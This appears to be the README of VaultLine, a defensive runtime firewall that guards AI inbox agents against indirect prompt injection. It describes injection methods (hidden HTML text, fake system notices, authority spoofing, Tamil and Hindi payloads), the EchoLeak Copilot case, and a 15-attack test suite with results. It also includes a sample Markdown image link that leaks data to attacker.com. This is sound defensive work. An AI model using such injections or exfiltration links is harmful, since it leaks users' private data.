<!-- Banner (Removed fixed height so it never stretches or distorts) -->
<p align="center">

  <a href="https://git.io/typing-svg">

    <img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=700&size=48&duration=2500&pause=1000&color=00F5D4&center=true&vCenter=true&width=600&height=70&lines=VaultLine" alt="VaultLine" />

  </a>

</p>


<!-- Title & Typing Subtitle -->
<p align="center">
  <img src="https://capsule-render.vercel.app/api?type=transparent&text=VaultLine&fontSize=64&fontColor=00F5D4&fontAlignY=65" alt="VaultLine" />
</p>


<div align="center">
  <img src="https://readme-typing-svg.demolab.com?font=Fira+Code&weight=600&size=18&duration=3000&pause=100000&color=C084FC&center=true&vCenter=true&width=900&height=50&lines=A+runtime+firewall+for+AI+agents.;Blocks+hidden+prompt+injections+and+risky+tool+calls.;Built+for+developers+and+security-focused+teams." alt="Typing SVG" />
</div>

<br/>

<!-- Tech Stack / Tools Logos (Remove or swap any you didn't use) -->
<p align="center">
  <a href="https://skillicons.dev">
    <img src="https://skillicons.dev/icons?i=python,fastapi,docker,git,github,vscode,linux&theme=dark" alt="Tech Stack Logos" />
  </a>
</p>

<!-- Optional: Traditional Badges Style (Keep whichever look you prefer!) -->
<p align="center">
  <img src="https://img.shields.io/badge/Python-3.11+-3776AB?style=for-the-badge&logo=python&logoColor=white" alt="Python" />
  <img src="https://img.shields.io/badge/FastAPI-009688?style=for-the-badge&logo=fastapi&logoColor=white" alt="FastAPI" />
  <img src="https://img.shields.io/badge/Docker-2496ED?style=for-the-badge&logo=docker&logoColor=white" alt="Docker" />
  <img src="https://img.shields.io/badge/Git-F05032?style=for-the-badge&logo=git&logoColor=white" alt="Git" />
  <img src="https://img.shields.io/badge/License-MIT-purple?style=for-the-badge" alt="License" />
</p>

<br/>

---
## Table of Contents

- [Abstract](#abstract)
- [Introduction](#introduction)
- [About VaultLine](#about-vaultline)
- [Key Features](#key-features)
- [How It Works](#how-it-works)
- [Methodology](#methodology)
- [System Architecture](#system-architecture)
- [Tech Stack](#tech-stack)
- [What Is Built](#what-is-built)
- [Evaluation Results](#evaluation-results)
- [Running Locally](#running-locally)
- [Limitations](#limitations)
- [Roadmap](#roadmap)


---

## Abstract

Tool-using AI agents such as inbox assistants that read emails, search documents, and send replies are increasingly vulnerable to *indirect prompt injection*, where hidden instructions embedded inside untrusted data hijack the agent into leaking sensitive information or executing unauthorized actions.

**VaultLine** is a lightweight, dual-boundary runtime firewall that wraps the agent–tool boundary using deterministic code-level rules rather than relying solely on fallible LLM prompt filters. By combining **input sanitization and taint tagging**, **provenance-aware taint tracking**, **per-tool permission tiers**, and **Human-in-the-Loop (HITL) approval gates**, VaultLine substantially reduces attack success rates while preserving high utility on benign tasks. Evaluated on a dummy mailbox benchmark inspired by **AgentDojo**, VaultLine logs every tool call in an immutable audit trail and provides a live, side-by-side red-team interface for real-time security testing.


---

## Introduction

Employees, founders, and students increasingly grant AI assistants broad permissions to read inboxes, web pages, and files and to act on their behalf (summarizing, replying, forwarding). Because LLMs process trusted instructions and untrusted external content in the same context window, a single crafted email containing hidden instructions can hijack the assistant to leak private data or send unauthorized messages with zero clicks from the user.

Real-world incidents highlight the severity of this threat:
- **EchoLeak (June 2025):** Researchers at Aim Security disclosed a critical flaw in Microsoft 365 Copilot (`CVE-2025-32711`, CVSS 9.3) where a normal-looking email slipped past Microsoft's prompt-injection classifier to exfiltrate data (later mitigated server-side).
- **AgentDojo Benchmark (NeurIPS 2024):** Across **97 realistic tasks and 629 security test cases**, even adding a secondary attack detector only reduced the attack success rate to **8%** not zero demonstrating that current standalone prompt defenses are not foolproof.

**VaultLine** addresses this gap by moving enforcement out of the LLM and into a deterministic, code-level firewall at the tool execution boundary.


---

## About VaultLine

 We built *VaultLine* (Agent Firewall) that helps AI inbox assistant users stay safe from hidden prompt injection attacks and data leaks by enforcing code level rules that verify every action against the user's task and track the origin of every address and message.

VaultLine operates strictly on *dummy mailboxes and synthetic data* with zero real personal data. It demonstrates both *safety* (blocking unauthorized data exfiltration and hijacked tool calls) and *usefulness* (allowing normal workflows to complete smoothly), avoiding naive "block everything" filters.

---

## Key Features

- **Dual-Boundary Protection:** Guards both before a tool executes (Policy & Permission Gate) and after untrusted data returns (Sanitizer & Taint Tagging).
- **Per-Tool Permission Tiers:** Enforces least privilege across tools (Tier 0: Read-Only Auto, Tier 1: Internal Write Log/Warn, Tier 2: External Action HITL/Block).
- **Provenance & Taint Tracking:** Marks the conversation state as `TAINTED` once untrusted content is ingested, automatically blocking outbound actions to recipients not present in the original trusted user prompt.
- **Hidden Text Sanitizer:** Strips HTML comments, `display:none` / white-on-white CSS, zero-width Unicode characters, and Markdown image exfiltration links (`![x](https://attacker.com?leak=...)`) before the model sees the content.
- **Human-in-the-Loop (HITL) Approval:** Pauses risky outbound tool calls (`send_email` to external domains or containing sensitive keywords) for explicit user approval.
- **Immutable Audit Logging:** Records timestamp, session ID, tool name, arguments, taint flag, guard decision (`ALLOW` / `BLOCK` / `ASK_HUMAN`), trigger reason, and added latency (ms).
- **Side-by-Side Live Red-Team Lab:** Allows judges and developers to inject custom payloads and compare the **Unprotected Agent** vs. **VaultLine-Protected Agent** in real time.
- **One-Click Policy Switcher:** Toggle between **Strict**, **Balanced**, and **Monitor Only** modes to visualize the security-vs-utility trade-off live.

---

## How It Works

1. *User Submits a Task:* A trusted prompt (e.g., "Summarise my latest email from Alice and reply to confirm tomorrow's meeting") enters the AI agent.
2. *Agent Proposes a Tool Call:* The LLM requests a tool call such as search_emails, read_email, read_doc, or send_email.
3. *Guard Layer A (Pre-Execution Gate):* VaultLine intercepts the call, checks its permission tier, verifies recipient provenance against the trusted prompt, scans for sensitive data patterns (OTPs, API keys, secrets), and either ALLOW`s, `BLOCK`s, or escalates to `ASK_HUMAN.
4. *Tool Execution & Audit Log:* Permitted calls execute against the dummy JSON/SQLite mailbox, and the full event is written to the audit log.
5. *Guard Layer B (Post-Execution Sanitizer):* Raw untrusted output is stripped of hidden formatting/exfiltration markdown, scanned for injection heuristics, and wrapped in explicit <untrusted_data source="..."> ... </untrusted_data> tags before returning to the LLM.
6. *Verified Completion:* The agent finishes the user's legitimate task without executing any hidden instructions embedded in the external content.

---
## Methodology

Our methodology follows an adversarial, measurement-driven loop inspired by **AgentDojo**:

1. **Baseline Threat Modeling & Harness Setup:**
   - Build a dummy mailbox and document store with **3+ core tools**: `read_email(id)`, `search_emails(query)`, `send_email(to, subject, body)`, and optional `read_doc(filename)`.
   - Construct an evaluation suite containing **10 benign user tasks** and **15–20 indirect prompt-injection attacks** across emails, dummy web pages, and text documents (covering direct overrides, hidden HTML/white text, Markdown image exfiltration, fake system notices, authority spoofing, and multilingual mutator tests in Tamil and Hindi).
2. **Deterministic State-Based Evaluation:**
   - Run every task on the **unprotected baseline agent** first to establish baseline metrics.
   - Instead of relying on an LLM-as-a-judge, evaluate success directly against actual mailbox state (e.g., whether an attacker-controlled email was actually sent or secret data was leaked).
3. **Layered Defense Implementation:**
   - Introduce **Guard Layer B** (hidden-text stripping + `<untrusted_data>` spotlighting) to break the instruction/data confusion.
   - Introduce **Guard Layer A** (permission tiers + taint tracking + allow-list + HITL gate) to enforce security guarantees in deterministic code even if an injection still fools the LLM.
4. **Ablation & Utility-Safety Trade-Off Tuning:**
   - Re-run the full benchmark across **Monitor Only**, **Balanced**, and **Strict** modes.
   - Report **Benign Utility (BU)**, **Utility Under Attack (UA)**, **Targeted Attack Success Rate (ASR)**, and **added latency overhead (ms)**, honestly documenting both blocked attacks and any false positives or residual edge cases.


---
## System Architecture

![VaultLine System Architecture](Sysarchdiag.png)



### Tech Stack

| Layer | Technology / Tool | Purpose |
| :--- | :--- | :--- |
| *Test Harness* | AgentDojo (MIT License) | Reference benchmark and indirect prompt-injection task patterns |
| *Agent Framework* | LangGraph / Plain Python | Tool-calling agent execution loop and state handling |
| *LLM & Cloud* | API-based LLM (e.g., Amazon Bedrock) | Reasoning and tool invocation under commercial API terms |
| *Backend* | FastAPI | Firewall policy checks, taint tracking, and audit endpoints |
| *Frontend / Demo UI* | Streamlit | Inbox assistant, side-by-side red-team lab, and audit view |
| *Storage & Audit Log* | SQLite / JSON (optional AWS DynamoDB) | Synthetic mailbox data and immutable tool-call audit log |
| *Languages* | English (primary); Tamil & Hindi | Primary evaluation tasks and multilingual mutator tests |


## What Is Built

- **Agent Loop ([`src/firewall/agent.py`](src/firewall/agent.py), [`src/firewall/run_agent.py`](src/firewall/run_agent.py)):** Executes a step-limited model-tool loop (`Agent`), wraps tool results with `source` and `trusted` tags, invokes a pre-tool `guard.check(...)` gate and a post-run `guard.check_output(...)` check, and prints traces via `firewall.run_agent`.
- **5 Sandboxed Tools ([`src/firewall/tools.py`](src/firewall/tools.py)):**
  - `read_inbox()` -> lists emails in `data/mailbox.json` (`trusted=False`)
  - `read_email(email_id)` -> returns line-numbered body `L1: ...` (`trusted=False`)
  - `search_web(query)` -> searches `data/web_pages.json` (`trusted=False`)
  - `read_file(name)` -> reads files in `data/files/` with traversal checks (`trusted=False`)
  - `send_email(to, subject, body)` -> appends to an in-memory `OUTBOX` list instead of sending real mail
- **Deterministic RulesGuard ([`src/firewall/contract.py`](src/firewall/contract.py), [`src/firewall/guard.py`](src/firewall/guard.py)):** Evaluates proposed tool calls without an LLM across `strict`, `balanced`, and `permissive` modes:
  - **Contract (`R1`):** Parses the trusted user request into allowed tools (`search_web`, `read_file`, and `send_email` only when requested) and named email recipients. Blocks out-of-contract calls.
  - **Recipient & Lookalike Checks (`R2`, `lookalike`):** After untrusted content is read, blocks lookalike recipients within edit distance 2 of trusted contacts in all modes, and holds (`ASK`) or blocks (`BLOCK`) unnamed recipients depending on strictness.
  - **Body Check (`R3`):** Holds (`ASK` in `balanced`/`permissive`, `BLOCK` in `strict`) outbound emails carrying canary secrets or URLs outside `TRUSTED_DOMAINS`.
  - **Argument Provenance (`_find_provenance`):** Traces flagged recipients, URLs, and canary strings back to the untrusted source ref, line number, and line text.
  - **Output Check (`check_output`):** Strips untrusted-source markdown images, markdown links, external URLs, and canary strings from `final_text`.
- **Models ([`src/firewall/gemini_model.py`](src/firewall/gemini_model.py), [`src/firewall/agent.py`](src/firewall/agent.py)):**
  - `GeminiModel`: Manual function-calling adapter for `gemini-3.5-flash-lite` via `google-genai` with retries and 60-second request timeouts.
  - `MockModel`: Deliberately gullible offline stand-in used for testing, CI checks, and the terminal/UI demos.
- **Evaluations & Canary Scoring ([`src/firewall/attacks.py`](src/firewall/attacks.py), [`src/firewall/tasks.py`](src/firewall/tasks.py), [`src/firewall/run_attacks.py`](src/firewall/run_attacks.py), [`src/firewall/run_tasks.py`](src/firewall/run_tasks.py)):**
  - 15 indirect prompt-injection attacks (`ATK-01` through `ATK-15`, including Tamil, Hindi, and Hinglish payloads) scored deterministically via `OUTBOX` recipients, fake canary secrets (`CANARIES`), and attacker-domain links in `final_text` (no LLM judge).
  - 20 normal utility tasks (`TSK-01` through `TSK-20`), checked programmatically for tool use, facts, and expected outbox messages.
- **Structured JSONL Audit Log ([`src/firewall/audit.py`](src/firewall/audit.py)):** Appends timestamped `AuditRecord` JSON lines (`timestamp`, `tool`, `args`, `result_summary`, `decision`, `rule`, `source`, `model`) to `logs/audit.jsonl` (or a caller-supplied log path).
- **Web Interface & Offline Demo ([`src/firewall/api.py`](src/firewall/api.py), [`src/firewall/run_ui.py`](src/firewall/run_ui.py), [`frontend/`](frontend/), [`demo.py`](demo.py)):**
  - FastAPI backend and React + Vite TypeScript UI with 6 views (`Results`, `Try an attack`, `Held letter`, `Guard rules`, `Ledger`, and `Attack catalogue`) using offline `@fontsource` fonts and the sandboxed `MockModel` for interactive checks (`POST /api/inspect`, `/api/approvals*`, `GET /api/contract`).
  - Interactive 6-scene terminal walkthrough (`demo.py`) that runs 100% offline with `MockModel` and reads saved JSON files from `results/`.

---

## Evaluation Results

Full per-file and summary tables generated by [`scripts/make_report.py`](scripts/make_report.py) are in [`docs/RESULTS.md`](docs/RESULTS.md):

| Configuration | Model | Real or mock stand-in | Attack runs succeeded / total | Among exposed runs | Tasks completed / total | Approvals per 20 tasks | Errors |
| :--- | :--- | :--- | :---: | :---: | :---: | :---: | :---: |
| No guard (baseline) (PARTIAL) | `gemini-3.5-flash-lite` | Real run | 5 / 44 (PARTIAL) | n/a | 16 / 20 | 0 | 1 (1 atk, 0 tsk) — PARTIAL |
| Rules guard (balanced) | `gemini-3.5-flash-lite` | Real run | 0 / 45 | 0 / 33 | 18 / 20 | 0 | 0 |
| No guard | `mock` | Mock stand-in | 10 / 15 | 10 / 15 | 17 / 20 | 0 | 0 |
| Rules guard (strict) | `mock` | Mock stand-in | 0 / 15 | 0 / 15 | 17 / 20 | 0 | 0 |
| Rules guard (balanced) | `mock` | Mock stand-in | 0 / 15 | 0 / 15 | 17 / 20 | 0 | 0 |
| Rules guard (permissive) | `mock` | Mock stand-in | 0 / 15 | 0 / 15 | 17 / 20 | 0 | 0 |

---

## Running Locally

```bash
# Run pytest suite (offline, no API key needed)
PYTHONPATH=src .venv/bin/python -m pytest -q

# Regenerate docs/RESULTS.md from saved results/*.json files
python3 scripts/make_report.py

# Run the offline 6-scene terminal demo (MockModel + saved results)
PYTHONPATH=src .venv/bin/python demo.py --no-pause

# Run offline attack and utility benchmarks with MockModel
PYTHONPATH=src .venv/bin/python -m firewall.run_attacks --guard rules --strictness balanced --model mock
PYTHONPATH=src .venv/bin/python -m firewall.run_tasks --guard rules --strictness balanced --model mock

# Start the FastAPI server and built React website (http://127.0.0.1:8000)
PYTHONPATH=src .venv/bin/python -m firewall.run_ui
```

To run `--model gemini`, set `GEMINI_API_KEY` and `GEMINI_MODEL=gemini-3.5-flash-lite` in `.env`.

---

## Limitations

- Small evaluation set: 15 attacks and 20 normal tasks, tested on one small real model (`gemini-3.5-flash-lite`) plus the `MockModel` stand-in.
- Dummy `.test` data and synthetic canary secrets only; no real mailboxes, files, or external mail servers are connected.
- Attacks that stay inside the task contract (for example, modifying body content sent to an explicitly named recipient) are not stopped.
- Attacks that trigger no tool call and emit no external link (for example, distorting a plain-text summary) are not stopped.
- The AgentDojo benchmark was not run.

---

## Roadmap

- MCP server wrapper exposing the `RulesGuard` contract and provenance gate to external MCP clients.
- AgentDojo evaluation slice to test against an external indirect prompt-injection benchmark.
- LLM-classifier ablation comparing four tiers: no guard, classifier only, deterministic `RulesGuard`, and deterministic rules combined with an escalating classifier.
